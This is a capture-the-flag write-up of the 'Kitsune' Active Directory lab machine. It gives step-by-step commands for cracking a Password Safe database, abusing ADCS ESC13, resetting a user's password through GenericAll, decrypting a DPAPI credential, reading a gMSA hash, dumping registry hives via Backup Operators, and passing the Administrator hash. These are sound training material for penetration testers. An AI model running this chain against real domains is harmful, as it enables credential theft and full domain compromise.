# Challenge Lab: Kitsune

# 🦊 Kitsune — Active Directory Machine Write-up

## 1. Machine Information

| Property | Value |
| --- | --- |
| Machine Name | Kitsune |
| Platform | HackSmarter |
| Operating System | Windows |
| Difficulty | Easy |
| Domain | `kitsune.local` |
| Domain Controller | `DC01.kitsune.local` |
| DC IP | `10.0.24.195` |
| Main Techniques | ADCS ESC13, GenericAll, DPAPI, ReadGMSAPassword, Backup Operators |

## 2. Attack Path

```
Guest SMB Access
      |
      v
Password Safe Database
      |
      v
Crack Master Password
      |
      v
ranch Credentials
      |
      v
ADCS - ESC13
      |
      v
HelpDesk Group Privileges
      |
      v
GenericAll over schlop
      |
      v
Reset schlop Password
      |
      v
WinRM Access
      |
      v
Decrypt PSCredential File
      |
      v
pebble Credentials
      |
      v
ReadGMSAPassword
      |
      v
svc_gmsa$ NTLM Hash
      |
      v
Backup Operators
      |
      v
Extract SAM, SYSTEM, SECURITY
      |
      v
Administrator NTLM Hash
      |
      v
Pass-the-Hash
      |
      v
Administrator Access
```

---

# 3. Enumeration

### 3.1. Nmap Scan

First, I performed a port scan to identify available services on the target.

```
nmap -sCV -p 53,88,135,389,445,636,3389,5985 10.0.24.195
```

Important discovered ports:

| Port | Service | Purpose |
| --- | --- | --- |
| 53 | DNS | Domain name resolution |
| 88 | Kerberos | AD authentication |
| 135 | MSRPC | Windows RPC |
| 389 | LDAP | Active Directory queries |
| 445 | SMB | File sharing |
| 636 | LDAPS | Encrypted LDAP |
| 3389 | RDP | Remote Desktop |
| 5985 | WinRM | Remote PowerShell |

The scan revealed that the target is an Active Directory Domain Controller.

Domain: `kitsune.local`

Hostname: `DC01.kitsune.local`

I added the hostname to `/etc/hosts`:

```
echo "10.0.24.195 DC01.kitsune.local DC01" | sudo tee -a /etc/hosts
```

**Why is this important?**

Kerberos relies on hostnames and Service Principal Names (SPNs). Using the correct hostname helps avoid authentication and DNS resolution problems.

---

# 4. Initial Access — Guest SMB

### 4.1. Enumerating SMB Shares

I tested whether the Guest account could access SMB without a password.

```
nxc smb 10.0.24.195 -u Guest -p '' --shares
```

The connection allowed Guest access and revealed an interesting share named `Files`.

I connected to it:

```
impacket-smbclient //DC01.kitsune.local/Files -no-pass
```

Inside the SMB client:

```
ls
```

The share contained several PDF files and an interesting file:

```
logins.psafe3
```

### 4.2. What is Password Safe?

Password Safe is a password manager that stores credentials inside an encrypted database.

The `.psafe3` file contains encrypted entries. A master password is required to open the database.

Instead of guessing the credentials individually, I attempted to recover the database's master password.

### 4.3. Recovering the Master Password

First, I converted the database into a format John the Ripper could process:

```
pwsafe2john logins.psafe3 > hash.txt
```

Then I used the RockYou wordlist:

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

To display the recovered password:

```
john hash.txt --show
```

After recovering the master password, I opened the database using Password Safe:

```
pwsafe
```

The database contained several credential entries, including:

- Duo Login
- Network Credentials
- SQL Credentials

The important entry was `Network Credentials`, associated with the `ranch` account.

### Why does this matter?

A password manager database can expose credentials that are reused across different services in an Active Directory environment.

---

# 5. Initial Domain Credentials — ranch

I tested the recovered `ranch` credentials against LDAP:

```
nxc ldap DC01.kitsune.local -u ranch -p '<RANCH_PASSWORD>'
```

The result confirmed successful authentication:

```
[+] kitsune.local\ranch:<redacted>
```

Now I had valid domain credentials.

The next step was to enumerate Active Directory Certificate Services (ADCS).

---

# 6. Privilege Escalation — ADCS ESC13

### 6.1. What is ADCS?

Active Directory Certificate Services is Microsoft's certificate infrastructure.

It allows domain users and computers to request certificates that can be used for authentication, encryption, and other purposes.

A certificate template defines:

- Who can request certificates.
- What the certificate can be used for.
- Which identity information is included.
- Which cryptographic settings are required.

Misconfigured templates can create privilege escalation opportunities.

### 6.2. Enumerating Certificate Templates

I used Certipy to enumerate ADCS:

```
certipy find -target DC01.kitsune.local -u ranch -p '<RANCH_PASSWORD>' -stdout -vulnerable
```

The enumeration identified:

```
CA: kitsune-DC01-CA
Template: Kitsune-User
Enabled: True
Client Authentication: True
```

Most importantly, the output showed:

```
Issuance Policies:
1.3.6.1.4.1.311.21.8...

Linked Groups:
CN=HelpDesk,CN=Users,DC=kitsune,DC=local

Vulnerability:
ESC13
```

### 6.3. What is ESC13?

ESC13 is an ADCS privilege escalation technique involving an issuance policy linked to an Active Directory security group.

An issuance policy is represented by an OID (Object Identifier).

In this configuration:

1. The `Kitsune-User` certificate template has an issuance policy.
2. That policy is linked to the `HelpDesk` group.
3. Domain Users have enrollment permission.
4. The template supports Client Authentication.
5. A certificate obtained through this configuration can provide group-related privileges during Kerberos authentication.

This means a user who can enroll in the template may obtain authentication with the privileges associated with the linked group.

### 6.4. Requesting a Certificate

I requested a certificate using the vulnerable template:

```
certipy req \
  -target DC01.kitsune.local \
  -u ranch \
  -p '<RANCH_PASSWORD>' \
  -template Kitsune-User \
  -ca kitsune-DC01-CA \
  -key-size 4096
```

The `-key-size 4096` parameter is important because the template requires a minimum RSA key length of 4096 bits.

The request successfully generated:

```
ranch.pfx
```

A PFX file contains the certificate and its associated private key.

### 6.5. Getting a Kerberos TGT

I used the certificate to authenticate:

```
certipy auth \
  -pfx ranch.pfx \
  -domain kitsune.local \
  -dc-ip 10.0.24.195
```

Certipy successfully obtained a TGT and saved the Kerberos credential cache:

```
ranch.ccache
```

I configured the cache:

```
export KRB5CCNAME=./ranch.ccache
```

To inspect the ticket:

```
klist
```

The important point is that the certificate-based authentication provides a Kerberos identity associated with the ESC13 group privilege.

**TGT (Ticket Granting Ticket)** is a Kerberos ticket used to request service tickets (TGS) from the KDC.

---

# 7. HelpDesk — GenericAll over schlop

### 7.1. Enumerating Active Directory Permissions

I needed to understand what the HelpDesk group could control.

I collected BloodHound data:

```
bloodyAD --host DC01.kitsune.local \
  -u ranch \
  -p '<RANCH_PASSWORD>' \
  get bloodhound
```

After importing the resulting ZIP file into BloodHound, I inspected the HelpDesk group's outbound object control.

The important relationship was:

```
HelpDesk
   |
   | GenericAll
   v
schlop
```

### 7.2. What is GenericAll?

`GenericAll` is a powerful Active Directory permission.

It grants full control over the target AD object within the scope of that permission.

Depending on the object type, this can allow actions such as:

- Modifying object attributes.
- Changing permissions.
- Resetting a user's password.
- Modifying group membership.

In this machine, HelpDesk had GenericAll over the `schlop` user.

Because the ESC13 certificate provided HelpDesk-related privileges, this permission could be used to reset `schlop`'s password.

### 7.3. Resetting schlop's Password

I used BloodyAD with Kerberos authentication:

```
bloodyAD --host DC01.kitsune.local \
  -d kitsune.local \
  -k \
  set password schlop '<NEW_PASSWORD>'
```

The result confirmed:

```
[+] Password changed successfully!
```

Now I had control over the `schlop` account.

### 7.4. Getting a Shell through WinRM

The `schlop` account was a member of the `Remote Management Users` group.

This group allows authorized users to connect through Windows Remote Management, provided the necessary access is configured.

I connected using Evil-WinRM:

```
evil-winrm -i DC01.kitsune.local -u schlop -p '<NEW_PASSWORD>'
```

I navigated to the Desktop:

```
cd C:\Users\schlop\Desktop
ls
```

The user flag was located there.

---

# 8. Credential Recovery — PSCredential and DPAPI

### 8.1. Finding the Credential File

While enumerating `schlop`'s Documents directory, I found:

```
networkAuth.cred
```

This file contained a serialized PowerShell `PSCredential` object.

A PSCredential object stores:

- Username
- Password as a SecureString

The password is protected using Windows DPAPI.

### 8.2. What is DPAPI?

DPAPI stands for Data Protection API.

It is a Windows mechanism for protecting sensitive information such as saved credentials.

DPAPI usually ties encrypted data to the user or machine security context.

This means that a credential encrypted in one Windows context can often be decrypted when the appropriate user or machine context is available.

The file contained an encrypted value beginning with:

```
01000000d08c9ddf...
```

This is a DPAPI blob, not a normal password hash.

### 8.3. Decrypting the PSCredential

I used PowerShell:

```
$cred = Import-CliXml -Path "networkAuth.cred"
```

To retrieve the username:

```
$cred.UserName
```

Output:

```
pebble
```

To retrieve the plaintext password:

```
$cred.GetNetworkCredential().Password
```

This returned the password belonging to `pebble`.

### 8.4. Testing pebble Credentials

I tested the recovered credentials over LDAP:

```
nxc ldap DC01.kitsune.local -u pebble -p '<PEBBLE_PASSWORD>'
```

Authentication succeeded.

I now had access as another domain user.

---

# 9. Privilege Escalation — ReadGMSAPassword

### 9.1. What is gMSA?

gMSA stands for Group Managed Service Account.

It is a special Active Directory account designed for Windows services and applications.

Unlike normal user accounts, its password is automatically managed by Active Directory.

Important characteristics:

- AD manages password rotation.
- Passwords are long and automatically generated.
- Authorized principals can retrieve the managed password.
- gMSA accounts can have permissions and group memberships like other AD accounts.

In this machine, the account was:

```
svc_gmsa$
```

### 9.2. Finding ReadGMSAPassword

BloodHound showed that `pebble` belonged to the `IT` group.

The `IT` group had the following permission:

```
IT
 |
 | ReadGMSAPassword
 v
svc_gmsa$
```

`ReadGMSAPassword` allows an authorized principal to retrieve the managed password information for a gMSA.

This was the next privilege escalation opportunity.

### 9.3. Retrieving the gMSA Hash

I used NetExec:

```
nxc ldap DC01.kitsune.local \
  -u pebble \
  -p '<PEBBLE_PASSWORD>' \
  --gmsa
```

The output revealed:

```
Account: svc_gmsa$
NTLM: <GMSA_NTLM_HASH>
PrincipalsAllowedToReadPassword: IT
```

This provided the NTLM hash for `svc_gmsa$`.

I verified the credentials:

```
nxc ldap DC01.kitsune.local \
  -u 'svc_gmsa$' \
  -H '<GMSA_NTLM_HASH>'
```

Authentication succeeded.

---

# 10. Privilege Escalation — Backup Operators

### 10.1. What is Backup Operators?

Backup Operators is a Windows security group.

Members of this group receive special backup and restore privileges.

These privileges can allow access to protected files and registry data through backup-related operations, even when normal file permissions would prevent access.

In this machine, `svc_gmsa$` was a member of Backup Operators.

### 10.2. Exploiting Backup Operators

I used NetExec's `backup_operator` module:

```
nxc smb DC01.kitsune.local \
  -u 'svc_gmsa$' \
  -H '<GMSA_NTLM_HASH>' \
  -M backup_operator
```

The module attempts to use backup-related privileges to retrieve important Windows registry hives.

It starts the RemoteRegistry service through a named pipe and saves:

```
HKLM\SAM
HKLM\SYSTEM
HKLM\SECURITY
```

These registry hives contain important credential-related information.

| Hive | Purpose |
| --- | --- |
| SAM | Local account password hashes |
| SYSTEM | System configuration and boot key material |
| SECURITY | LSA secrets and cached logon-related data |

The module can save and download these files for offline analysis.

### 10.3. Why are SAM and SYSTEM Both Needed?

The SAM hive stores account password hashes in encrypted form.

The SYSTEM hive contains the boot key material required to decrypt the SAM data.

Therefore, having only SAM is not sufficient for the normal offline hash extraction process.

The SECURITY hive is also useful because it contains LSA secrets, including machine account and DPAPI-related secrets.

---

# 11. Extracting Credentials with Impacket

After obtaining the registry hives, I used Impacket's `secretsdump`:

```
impacket-secretsdump \
  -sam SAM \
  -system SYSTEM \
  -security SECURITY \
  LOCAL
```

The tool extracted several types of information.

### 11.1. SAM Hashes

Example output:

```
Administrator:500:LM_HASH:NT_HASH:::
Guest:501:LM_HASH:NT_HASH:::
```

The important field is the NT hash.

The format is:

```
username:RID:LM_hash:NT_hash
```

The NT hash can be used for NTLM authentication where Pass-the-Hash is permitted.

### 11.2. MACHINE.ACC

The output also contained:

```
KITSUNE\DC01$
```

This represents the Domain Controller's computer account credentials.

The output included AES keys and an NTLM hash.

Machine account credentials are used by the computer to authenticate within the domain.

### 11.3. DPAPI_SYSTEM

The output included:

```
DPAPI_SYSTEM
dpapi_machinekey
dpapi_userkey
```

These are machine-level DPAPI secret keys used in decrypting certain machine-protected data.

### 11.4. NL$KM

`NL$KM` is a secret key associated with Windows cached domain logon credential protection.

It is useful when analyzing cached domain logon information.

**Important:** Do not confuse a machine account hash, a local SAM hash, and a domain user's NT hash. They represent different account and authentication contexts.

---

# 12. Final Access — Pass-the-Hash

After extracting the Administrator NT hash, the final step was to authenticate without knowing the plaintext password.

This technique is called Pass-the-Hash (PtH).

Instead of supplying a password, the NTLM hash is supplied directly to an authentication tool.

I used Evil-WinRM:

```
evil-winrm \
  -i DC01.kitsune.local \
  -u Administrator \
  -H '<ADMINISTRATOR_NT_HASH>'
```

If authentication succeeds, an Administrator PowerShell session is established.

I navigated to the Desktop:

```
cd C:\Users\Administrator\Desktop
ls
```

Then retrieved the root flag:

```
cat root.txt
```

This completed the machine.

---

# 13. Key Takeaways

| Technique | What I learned |
| --- | --- |
| SMB Guest Access | Anonymous or Guest access can expose sensitive files |
| Password Safe | Encrypted password databases may contain reusable credentials |
| ADCS ESC13 | Issuance policies can be linked to privileged AD groups |
| Kerberos TGT | TGTs are used to request service tickets |
| GenericAll | Full control over an AD object can allow password resets |
| Evil-WinRM | Remote PowerShell access through WinRM |
| DPAPI | Windows protects stored credentials using user/machine security context |
| PSCredential | PowerShell can store encrypted credentials in XML |
| ReadGMSAPassword | Authorized users can retrieve managed service account passwords |
| Backup Operators | Backup privileges can expose protected registry data |
| secretsdump | Extracts password hashes and LSA secrets from registry hives |
| Pass-the-Hash | NTLM authentication using a hash instead of plaintext password |

## 14. Final Attack Chain

The machine was compromised by chaining multiple Active Directory weaknesses rather than exploiting one isolated vulnerability.

```
Guest
  |
  v
Password Safe
  |
  v
ranch
  |
  v
ESC13
  |
  v
HelpDesk
  |
  v
GenericAll -> schlop
  |
  v
DPAPI -> pebble
  |
  v
ReadGMSAPassword -> svc_gmsa$
  |
  v
Backup Operators
  |
  v
Administrator NTLM Hash
  |
  v
Pass-the-Hash
  |
  v
Administrator
```

**Main lesson:** Active Directory privilege escalation often happens through a chain of permissions, stored credentials, certificate misconfigurations, and service account privileges. Understanding how these relationships connect is more important than memorizing individual commands.